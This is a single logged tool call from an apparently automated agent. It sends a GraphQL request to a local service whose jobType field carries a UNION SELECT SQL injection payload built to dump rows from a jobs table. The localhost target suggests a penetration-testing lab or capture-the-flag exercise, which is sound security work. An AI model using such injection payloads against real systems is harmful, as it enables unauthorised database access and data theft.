# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect data.jobs array with actual row values from the jobs table","directly_call_identifier":"union_select_all_jobs_rows","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal'' UNION SELECT id,type,1,4 FROM jobs-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32809/graphql/"}}
```

